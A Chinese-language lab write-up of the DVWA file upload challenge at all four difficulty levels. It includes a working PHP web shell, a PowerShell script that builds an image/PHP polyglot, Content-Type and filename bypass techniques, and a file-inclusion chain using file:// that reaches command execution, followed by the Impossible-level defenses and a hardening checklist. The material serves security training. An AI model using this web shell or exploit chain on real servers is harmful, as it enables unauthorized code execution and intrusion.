# 文件上传 — DVWA（四难度全解）

!!! info "环境信息"

    靶场：DVWA（XAMPP + Apache 2.4 + PHP 8.2 + MariaDB）
    难度：Low / Medium / High / Impossible
    地址：`http://localhost/dvwa/vulnerabilities/upload/`
    工具：浏览器、Burp Suite、自写 Python 验证脚本

---

## 一、漏洞原理：上传漏洞到底是"能传文件"还是"能执行代码"

很多人以为文件上传漏洞 = "能往服务器传文件"。这是错的。

**能传文件本身危害有限**，真正致命的是：传上去的文件被服务器**当成代码执行**。

所以一个可利用的文件上传漏洞，必须同时满足两个条件：

```
① 投放能力：能写文件到服务器
② 执行能力：存在一个机制，把该文件当代码解析
```

**严重性 = 投放能力 × 执行能力。缺任何一个，都拿不到 RCE。**

这个模型能解释下面所有现象：

| 难度 | 投放 | 执行入口 | 结果 |
|---|---|---|---|
| Low | 任意文件 | Apache 按 `.php` 解析 | 直接 RCE |
| Medium | 伪造 Content-Type 后任意文件 | Apache 按 `.php` 解析 | 直接 RCE |
| High | 只能传图片马 | **Apache 已拒绝解析**（需 `.php` 结尾） | **执行入口断了一个** |
| High（组合） | 只能传图片马 | **`include()` 无视扩展名** | RCE |

本模块最有价值的部分在 High：**它把"投放"和"执行"之间的路剪断了，但服务器上还有第二条路。**

---

## 二、Low —— 零校验

### 源码

```php
// vulnerabilities/upload/source/low.php
if( isset( $_POST[ 'Upload' ] ) ) {
    $target_path  = DVWA_WEB_PAGE_TO_ROOT . "hackable/uploads/";
    $target_path .= basename( $_FILES[ 'uploaded' ][ 'name' ] );   // ← 原样使用文件名

    if( !move_uploaded_file( $_FILES[ 'uploaded' ][ 'tmp_name' ], $target_path ) ) {
        $html .= '<pre>Your image was not uploaded.</pre>';
    } else {
        $html .= "<pre>{$target_path} succesfully uploaded!</pre>";
    }
}
```

**19 行代码，零校验**：不看扩展名、不看 Content-Type、不看大小、不检查是不是图片。

### 实测

| 文件名 | 上传 | 访问结果 |
|---|---|---|
| `shell.php` | ✅ | **✅ PHP 执行，输出 `SHELL_OK \| OS=WINNT`** |
| `shell.txt` | ✅ | ❌ 源码原样输出 |

### 利用

**① 准备 `shell.php`：**

```php
<?php
if(isset($_GET['cmd'])){
    echo "<pre>";
    system($_GET['cmd']);
    echo "</pre>";
} else {
    echo "SHELL_OK | OS=" . PHP_OS;
}
?>
```

**② 上传** —— 页面返回：

```
../../hackable/uploads/shell.php succesfully uploaded!
```

**③ 访问**

```
http://localhost/dvwa/hackable/uploads/shell.php?cmd=whoami
```

返回：

```
desktop-ljj6k3u\zhuanz
```

**命令执行成立。**

---

## 三、Medium —— 只校验"客户端自己报的类型"

### 源码

```php
// vulnerabilities/upload/source/medium.php
$uploaded_type = $_FILES[ 'uploaded' ][ 'type' ];   // ← 关键
$uploaded_size = $_FILES[ 'uploaded' ][ 'size' ];

if( ( $uploaded_type == "image/jpeg" || $uploaded_type == "image/png" ) &&
    ( $uploaded_size < 100000 ) ) {
    move_uploaded_file( $_FILES[ 'uploaded' ][ 'tmp_name' ], $target_path );
```

### 漏洞点

`$_FILES['uploaded']['type']` 的值来自 HTTP 请求里的 `Content-Type` 头：

```
Content-Disposition: form-data; name="uploaded"; filename="shell.php"
Content-Type: application/octet-stream          ← 这一行是【浏览器】填的
```

**这个头完全由客户端控制。** 服务端拿它当"文件类型"，等于问小偷"你带的是不是刀"。

注意：medium **完全没有检查扩展名**。

### 实测

| 请求 | 上传 | 访问 |
|---|---|---|
| `.php` + `Content-Type: image/png` | ✅ | **✅ 执行成功** |
| `.php` + `Content-Type: application/octet-stream` | ❌ 被拒 | — |
| `.txt` + `Content-Type: image/png` | ✅ | ❌ 源码输出（扩展名不是 .php） |

### 利用（Burp 手工）

```
1. 浏览器选 shell.php → 点 Upload
2. Burp 拦截请求，找到 multipart 段：
      Content-Disposition: form-data; name="uploaded"; filename="shell.php"
      Content-Type: application/octet-stream
3. 把 Content-Type 改成 image/png
4. 放行
5. 访问 /hackable/uploads/shell.php?cmd=whoami
```

**Medium = 一个请求头的事。**

---

## 四、High —— 三道校验，以及 13 种绕过的全部失败

### 源码

```php
// vulnerabilities/upload/source/high.php
$uploaded_name = $_FILES[ 'uploaded' ][ 'name' ];
$uploaded_ext  = substr( $uploaded_name, strrpos( $uploaded_name, '.' ) + 1);
$uploaded_size = $_FILES[ 'uploaded' ][ 'size' ];
$uploaded_tmp  = $_FILES[ 'uploaded' ][ 'tmp_name' ];

if( ( strtolower( $uploaded_ext ) == "jpg" ||
      strtolower( $uploaded_ext ) == "jpeg" ||
      strtolower( $uploaded_ext ) == "png" ) &&          // ① 扩展名
    ( $uploaded_size < 100000 ) &&                        // ② 大小
    getimagesize( $uploaded_tmp ) ) {                     // ③ 真的是图片
    move_uploaded_file( $uploaded_tmp, $target_path );
```

**三道校验：扩展名白名单 + 大小限制 + `getimagesize()` 真实性检查。**

其中 `getimagesize()` 最难绕——它会读取文件头，验证是不是合法图片格式。

### 第一轮：13 种文件名技巧，全部失败

用 Python 手工构造 multipart body（这样才能精确控制 filename 里的原始字节），逐个测试：

| # | 技巧 | 发送的 filename | 结果 |
|---|---|---|---|
| — | 基准 | `t_plain.php` | ❌ 扩展名被拒 |
| — | 基准 | `t_base.png` | ✅ 传上去，❌ 不执行 |
| ① | **空字节** | `t_null.php\x00.png` | ❌ 被拒（PHP 8 拒绝空字节） |
| ② | **NTFS 数据流** | `t_ads.php:.png` | ✅ 传上去，但落地是 **0 字节** 的 `t_ads.php` → 不执行 |
| ③ | 结尾点 | `t_dot.php.` | ❌ 被拒 |
| ④ | 结尾空格 | `t_sp.php ` | ❌ 被拒 |
| ⑤ | **双扩展名** | `t_double.php.png` | ✅ 传上去，**❌ 不执行** |
| ⑥ | 大写 | `t_upper.PHP` | ❌ 被拒 |
| ⑦ | 结尾换行 | `t_nl.php\n` | ❌ 被拒 |
| ⑧ | 点+空格 | `t_ds.php .` | ❌ 被拒 |
| ⑨ | `.phtml` | `t_phtml.phtml` | ❌ 被拒 |
| ⑩ | 分号 | `t_semi.php;.png` | ✅ 传上去，`t_semi.php` → 404 |
| ⑪ | 反斜杠 | `t_bs.php\.png` | ✅ 但被 `basename()` 截成 `.png` |

### ★ 关键发现：教科书说"双扩展名可绕过"，在这里无效

网上大量文章说 `shell.php.png` 可以绕过。**在本机实测：不执行。**

原因在 Apache 配置：

```apache
# E:\xampp\apache\conf\extra\httpd-xampp.conf
<FilesMatch "\.php$">                        ← 结尾的 $ 是决定性的
SetHandler application/x-httpd-php
</FilesMatch>
```

**`\.php$` 要求文件名必须以 `.php` 结尾。**

- `shell.php.png` 以 `.png` 结尾 → 不匹配 → Apache 当图片发出去
- 而扩展名校验要求结尾是 `.png` / `.jpg`

**两个条件互相矛盾 → 单靠上传模块，无解。**

> 旧版 Apache 若使用 `AddHandler application/x-httpd-php .php`，
> `shell.php.png` 有可能被执行（Handler 优先级高于 Type）。
> **所以同一个 payload 在不同环境结果不同 —— 必须实测。**

### 第二轮：多语言文件 + 文件包含，链式打穿

上传模块的路堵死了，但服务器上还有**第二个执行入口**。

#### 差异对比

| 访问方式 | 结果 |
|---|---|
| Apache 直接请求 `/hackable/uploads/hi.png` | `Content-Type: image/png`，返回 **PNG 字节 + `<?php` 源码原文** |
| `include()` 包含同一个 `hi.png` | **当 PHP 解析，执行** |

**`include()` 是"读文件内容当代码解析"，扩展名对它没有任何意义。**

#### 第一步：构造「图片 + PHP」多语言文件

```powershell
# 1x1 合法 PNG + 追加 PHP 代码
$png = [byte[]](0x89,0x50,0x4E,0x47,0x0D,0x0A,0x1A,0x0A,
  0x00,0x00,0x00,0x0D,0x49,0x48,0x44,0x52,0x00,0x00,0x00,0x01,0x00,0x00,0x00,0x01,
  0x08,0x02,0x00,0x00,0x00,0x90,0x77,0x53,0xDE,
  0x00,0x00,0x00,0x0C,0x49,0x44,0x41,0x54,0x78,0xDA,0x63,0xF8,0xFF,0xFF,0x3F,0x00,0x05,
  0xFE,0x02,0xFE,0xA7,0x35,0xC9,0xF7,0x00,0x00,0x00,0x00,0x49,0x45,0x4E,0x44,0xAE,0x42,0x60,0x82)

$php = "<?php if(isset(`$_GET['cmd'])){ echo '<pre>'; system(`$_GET['cmd']); echo '</pre>'; } else { echo 'POLYGLOT_OK'; } ?>"

[IO.File]::WriteAllBytes("$env:USERPROFILE\Downloads\hi.png",
  $png + [Text.Encoding]::ASCII.GetBytes("`n") + [Text.Encoding]::ASCII.GetBytes($php))
```

**验证：**

- `getimagesize()` / PIL 能正常识别为合法 PNG → ✅ 通过第三道校验
- 右键「打开方式 → 照片」能正常显示 → 肉眼确认是真图片

#### 第二步：上传（high 难度）

```
../../hackable/uploads/hi.png succesfully uploaded!
```

**扩展名 ✅　大小 ✅　getimagesize ✅ —— 三道校验全过。**

#### 第三步：直接访问，确认不执行

```
http://localhost/dvwa/hackable/uploads/hi.png
```

→ 返回图片字节，PHP 未执行。**符合预期。**

#### 第四步：绕过 fi/high 的黑名单

`fi` 模块 high 难度的过滤：

```php
// vulnerabilities/fi/source/high.php
$file = $_GET[ 'page' ];
if( !fnmatch( "file*", $file ) && $file != "include.php" ) {
    echo "ERROR: File not found!";
    exit;
}
```

**要求 `$file` 必须以 `file` 开头 —— 黑名单思路。**

**而 PHP 的 `file://` 协议封装器，正好以 `file` 开头。**

#### 第五步：执行

```
http://localhost/dvwa/vulnerabilities/fi/?page=file:///E:/xampp/htdocs/dvwa/hackable/uploads/hi.png
```

→ 页面出现 `POLYGLOT_OK | OS=WINNT`（PHP 已执行）

加命令参数：

```
http://localhost/dvwa/vulnerabilities/fi/?page=file:///E:/xampp/htdocs/dvwa/hackable/uploads/hi.png&cmd=whoami
```

→ `<pre>desktop-ljj6k3u\zhuanz</pre>`

```
&cmd=hostname
→ <pre>DESKTOP-LJJ6K3U</pre>
```

**全程 high 难度，一次安全等级都没有切换。**

### 攻击链总结

```
① 构造 图片+PHP 多语言文件
        ↓
② upload(high) 上传 → 三道校验全过，文件落到 web 目录
        ↓
③ 直接访问 → 不执行（Apache 要求 .php 结尾）
        ↓
④ fi(high) 用 file:// 绕过 fnmatch("file*") 黑名单
        ↓
⑤ include() 无视扩展名 → PHP 执行 → RCE
```

---

## 五、Impossible —— 结构性防御

### 源码

```php
// vulnerabilities/upload/source/impossible.php
checkToken( $_REQUEST[ 'user_token' ], $_SESSION[ 'session_token' ], 'index.php' );

$uploaded_ext  = substr( $uploaded_name, strrpos( $uploaded_name, '.' ) + 1);
$uploaded_type = $_FILES[ 'uploaded' ][ 'type' ];

// ① 随机文件名（16 字节 = 32 位 hex）
$random_name = bin2hex( random_bytes(16) ) . '.' . $uploaded_ext;
$target_file = $random_name;

if( ( strtolower( $uploaded_ext ) == 'jpg' || ... == 'png' ) &&
    ( $uploaded_size < 100000 ) &&
    ( $uploaded_type == 'image/jpeg' || ... == 'image/png' ) &&
    getimagesize( $uploaded_tmp ) ) {

    // ② 重新编码图片 —— 剥离一切附加内容
    if( $uploaded_type == 'image/jpeg' ) {
        $img = imagecreatefromjpeg( $uploaded_tmp );
        imagejpeg( $img, $temp_file, 100);
    } else {
        $img = imagecreatefrompng( $uploaded_tmp );
        imagepng( $img, $temp_file, 9);
    }
    imagedestroy( $img );

    // ③ 从临时目录移动到 web 根
    rename( $temp_file, ( getcwd() . DIRECTORY_SEPARATOR . $target_path . $target_file ) );
}
```

### 三层防御各自挡住什么

| 防御 | 作用 |
|---|---|
| **随机文件名** | 攻击者**猜不到**上传后的路径，即使传上去也无法引用 |
| **重新编码**（`imagecreatefrompng` → `imagepng`） | **只读取像素，重建一张新图**，文件里所有附加字节被丢弃 |
| **三重校验** | 挡住直接传 `.php` |

### ★ 为什么"重新编码"是根本性防御

```
攻击者的文件：  [PNG 头][PNG 数据][PHP 代码]
                          ↓
              imagecreatefrompng()  只读像素
                          ↓
              新文件：      [全新 PNG][没有 PHP]
```

**这不是"检测恶意代码"，是"重新生成一张图"。**

**你的 PHP 代码根本没有机会进入最终文件。**

**这与 XSS 中 `htmlspecialchars()` 的思路完全一致：不是列举攻击，而是消除"数据变成代码"的能力。**

---

## 六、防御要点总结

### 黑名单 vs 白名单

| | 例子 | 问题 |
|---|---|---|
| **黑名单** | `fnmatch("file*", $file)` | 只想到"文件名以 file 开头"，没想到"**协议**也以 file 开头" |
| **白名单** | `switch($file){ case "file1.php": ... }` | **没有构造空间** |

`fi/impossible.php` 用的是白名单：

```php
switch( $file ) {
    case "file1.php": break;
    case "file2.php": break;
    case "file3.php": break;
    default: exit;
}
```

### 拦截特征 vs 消除能力

```
Low/Medium/High:  "我要拦住这个特征"   → 换个方式就绕过
Impossible:       "我要让它没法被利用" → 结构性消除
```

### 完整防御清单

1. **白名单扩展名**（不是黑名单）
2. **`getimagesize()` 或文件头魔数校验**
3. **重新编码图片**（GD / Imagick）
4. **随机化文件名**，且保存到 web 根**之外**
5. **上传目录禁止执行**（`php_admin_flag engine off` 或 `RemoveHandler`）
6. **限制大小、限制类型、限制目录权限**
7. **不要把用户上传目录放在可被 `include` 的位置**

> **第 5、7 条最容易被忽略** —— 本关 high 的失败，正是因为"上传目录可执行 + 系统存在 include 入口"同时成立。

---

## 七、踩坑与复盘

### 坑 1：0 字节的 shell（真实踩过）

第一次打 low，上传后页面一片空白，以为漏洞不存在。

排查发现：本地 `shell.php` 是 **0 字节** —— 保存时没写进内容。

```powershell
$b = [IO.File]::ReadAllBytes("shell.php")
"大小: $($b.Length)"        # → 0
```

**空文件 → PHP 没代码 → 输出空 → HTTP 200 但页面空白。**

**教训：验证的第一步是确认"文件真的上去了、大小对不对"，而不是怀疑"漏洞不存在"。**

### 坑 2：判断执行成功的条件写错（3 次）

| # | 错误写法 | 后果 |
|---|---|---|
| 1 | `if b"PWNED" in body` | PHP 源码里也有 `PWNED` 这个词 → **把"源码输出"误判成"执行成功"** |
| 2 | `requests.get()` 而非 `s.get()` | 丢 cookie → fi 页面全部 302 跳登录页 |
| 3 | `body.startswith(MARKER)` | PNG 字节在前、标记在中间 → 明明执行了却判定失败 |

**三个都是"测试逻辑的 bug"，不是"漏洞不存在"。**

**正确的判断方式：用一个只出现在执行输出、不出现在源码里的唯一标记，并检查它出现的位置。**

### 坑 3：教科书结论不能直接套用

| 教科书说法 | 本机实测 |
|---|---|
| `.php.png` 双扩展名可绕过 | ❌ 本机 Apache 用 `<FilesMatch "\.php$">` → **无效** |
| 空字节 `%00` 截断 | ❌ PHP 8 拒绝空字节 → **无效** |
| NTFS 数据流 `shell.php:.png` | ⚠️ 能上传，但落地是 0 字节 → **不可用** |

**同一个 payload 在 Apache 版本 / 配置 / PHP 版本不同的环境下结果完全不同。**

---

## 八、一句话总结

> **文件上传漏洞的本质不是"能传文件"，而是"传上去的文件能被当代码执行"。**
>
> **严重性 = 投放能力 × 执行能力。**
>
> **high 的上传模块把执行入口剪断了，但系统里还有 `include()` —— 两条"防了但没防住"的路叠在一起，就是完整的 RCE 链。**
>
> **真正的防御不是"拦住恶意文件"，而是"让它没有机会成为代码" —— 重新编码一张图，比任何黑名单都可靠。**

---

## 附：环境配置证据

```apache
# E:\xampp\apache\conf\extra\httpd-xampp.conf
LoadModule php_module "E:/xampp/php/php8apache2_4.dll"

<FilesMatch "\.php$">
    SetHandler application/x-httpd-php
</FilesMatch>
```

**`\.php$` 中的 `$` 是本篇的关键——它决定了"双扩展名绕过"在本环境失效。**
